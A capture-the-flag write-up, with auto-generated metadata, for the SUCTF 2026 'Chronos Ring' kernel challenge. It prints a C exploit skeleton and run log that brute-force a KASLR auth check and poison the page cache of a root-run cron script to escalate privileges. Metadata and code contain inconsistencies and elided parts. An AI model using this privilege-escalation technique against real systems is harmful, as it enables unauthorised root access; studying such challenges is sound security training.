---
title: "Chronos Ring"
contest: "suctf-2026-writeups"
year: "2026"
difficulty: "medium"
vuln_type: "pwn_kernel"
tags:
  - "Pwn"
  - "Difficulty"
  - "Hard"
  - "Flag"
  - "SUCTF"
  - "VGhhc19BU19XSEFUX1Vfd0FudF9mbGFnX2ZsYWdfZmxhZyEhIQ"
attack_chain: "$ checksec chronos_ring.ko → insmod /chronos_ring.ko"
key_payload: "CTF{VGhhc19BU19XSEFUX1Vfd0FudF9mbGFnX2ZsYWdfZmxhZyEhIQ==}"
one_liner: "Chronos Ring"
lesson: "- **Page cache poisoning** is a powerful kernel attack — if you can write to a file's page cache and mark it dirty, the OS treats your modifications as the real file content without ever touching disk.
- **KASLR brute force** with coarse alignment (2MB) is practical — 1024 guesses take under a second in ioctl calls.
- **FNV-1a hash** as a filename filter is trivially brute-forced.
- **Root cron helpers** that execute scripts from world-readable locations are a classic privesc target once you hav"
quality: "medium"
full_path: "suctf-2026-writeups-Chronos Ring.full.md"
meta_path: "suctf-2026-writeups-Chronos Ring.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "Chronos Ring"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 4
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hax1ng/suctf-2026-writeups/blob/main/pwn/chronosring.md"
wp_author: "hax1ng"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（suctf-2026-writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: suctf-2026-writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Chronos Ring

# Chronos Ring

**Category:** Pwn | **Difficulty:** Hard | **Flag:** `SUCTF{VGhhc19BU19XSEFUX1Vfd0FudF9mbGFnX2ZsYWdfZmxhZyEhIQ==}`

## TL;DR
Kernel module exploitation via page cache poisoning. Brute-force a KASLR auth check, use the module's "view" mechanism to overwrite the page cache of a root-executed script (`/tmp/job`), achieving privilege escalation to read the flag.

## What We're Given
- `bzImage` — Linux 6.12.0 kernel (KASLR, PTI, SMP 2, kCFI)
- `chronos_ring.ko` — Custom kernel module
- `initramfs.cpio.gz` — Root filesystem
- QEMU launch script with 96M RAM, KVM
- Remote target at `101.245.64.169:10000`

The init script loads the module at `/dev/chronos_ring` (world-accessible), puts the flag at `/flag` (root-only), and runs a root helper that executes `/tmp/job` every 3 seconds.

## Initial Recon

```
$ checksec chronos_ring.ko
    Canary found, NX enabled, No PIE (relocatable .ko)
$ strings chronos_ring.ko | grep -E "(kfree|remap_pfn|pin_user|read_cache|set_page_dirty)"
    kfree, remap_pfn_range, pin_user_pages_fast, read_cache_page, set_page_dirty
```

The module uses page-pinning APIs and `read_cache_page` / `set_page_dirty` — strongly suggesting a page cache manipulation attack.

From the init script:
```sh
insmod /chronos_ring.ko
chmod 666 /dev/chronos_ring
# Root helper runs /tmp/job every 3 seconds
while true; do /bin/sh /tmp/job; sleep 3; done &
```

## The Vulnerability / Trick

The module provides 10 ioctl commands that implement a "time ring buffer" with snapshot/view capabilities:

| Ioctl | Name | Function |
|-------|------|----------|
| 0x1001 | CREATE_BUF | Allocates a kernel page buffer |
| 0x1002 | AUTH | KASLR-based authentication gate |
| 0x1003 | PIN_PAGE | Pins a user page (FOLL_WRITE) |
| 0x1004 | LOAD_FILE | Loads a file's page cache page (requires filename "job") |
| 0x1005 | CREATE_VIEW | Creates a view referencing the file page |
| 0x1006 | UNFREEZE | Releases frozen state |
| 0x1007 | WRITE_BUF | Writes user data to buf's kernel page |
| 0x1008 | SYNC_VIEW | Copies buf content to view page + `set_page_dirty()` |
| 0x1009 | GET_STATUS | Returns state info |
| 0x100a | DESTROY_BUF | Frees the buffer |

**The core attack: SYNC_VIEW (0x1008) copies data from the buf's kernel page into the view's page (which is a file page cache page), then calls `set_page_dirty()`.** This means we can overwrite any page-cache-backed file's content — specifically `/tmp/job`, which root executes every 3 seconds.

**Auth bypass:** The AUTH check computes `(kfree_addr >> 4) & 0xfffffffffffe0000 ^ user_key == 0xf372fe94f82b3c6e`. With KASLR using 2MB alignment, there are only ~1024 possible kfree addresses to try.

**File filter:** LOAD_FILE checks the file's dentry name against FNV-1a hash `0xddd42fdc`. Brute-forcing reveals this matches the string `"job"` — exactly the filename of the root helper at `/tmp/job`.

## Building the Exploit

The exploit flow:

```c
// 1. Create kernel buffer
ioctl(dev, IOCTL_CREATE_BUF, 0);

// 2. Brute-force KASLR auth (max ~1024 tries)
for (int i = 0; i < 1024; i++) {
    uint64_t kfree = 0xffffffff81000000 + i * 0x200000 + KFREE_OFFSET;
    uint64_t derived = (kfree >> 4) & 0xfffffffffffe0000;
    struct auth_arg a = { .key = derived ^ AUTH_TARGET };
    if (ioctl(dev, IOCTL_AUTH, &a) == 0) break;  // Found it!
}

// 3. Write exploit script to buf via mmap
char *mapped = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED, dev, 0);
memcpy(mapped, "#!/bin/sh\nchmod 644 /flag\ncp /flag /tmp/f\nchmod 644 /tmp/f\n", ...);

// 4. Pin a user page (required by the module's state machine)
ioctl(dev, IOCTL_PIN_PAGE, &user_page_addr);

// 5. Load /tmp/job's page cache page
int job_fd = open("/tmp/job", O_RDONLY);
ioctl(dev, IOCTL_OPEN_FILE, &(struct { uint32_t fd; uint32_t idx; }){job_fd, 0});

// 6. Create view pointing to the file page
ioctl(dev, IOCTL_CREATE_VIEW, 0);

// 7. Sync: copies our payload from buf -> /tmp/job page cache + set_page_dirty
ioctl(dev, IOCTL_SYNC_VIEW, &(struct { ... }){.size = 4096});

// 8. Wait for root to execute poisoned /tmp/job -> flag is copied to /tmp/f
```

## Running It

```
$ /tmp/exp
[*] SU_Chronos_Ring1 Exploit
[+] Creating buffer...
[+] Brute-forcing KASLR auth...
  [+] Auth OK at slot 429, kfree=0xffffffffb6d762b0
[+] mmap'ing buffer...
  Wrote payload via mmap
[+] Pinning user page...
[+] Opening /tmp/job...
  Current: #!/bin/sh
echo 'Root helper is running safely...'
[+] Creating view...
[+] Syncing to page cache...
  sync_view: 0
[+] Page cache poisoned! Waiting for root cron...

[+] FLAG: SUCTF{VGhhc19BU19XSEFUX1Vfd0FudF9mbGFnX2ZsYWdfZmxhZyEhIQ==}
```

## Key Takeaways
- **Page cache poisoning** is a powerful kernel attack — if you can write to a file's page cache and mark it dirty, the OS treats your modifications as the real file content without ever touching disk.
- **KASLR brute force** with coarse alignment (2MB) is practical — 1024 guesses take under a second in ioctl calls.
- **FNV-1a hash** as a filename filter is trivially brute-forced.
- **Root cron helpers** that execute scripts from world-readable locations are a classic privesc target once you have a kernel primitive.
- The flag base64-decodes to `Thas_AS_WHAT_U_wAnt_flag_flag_flag!!!`.
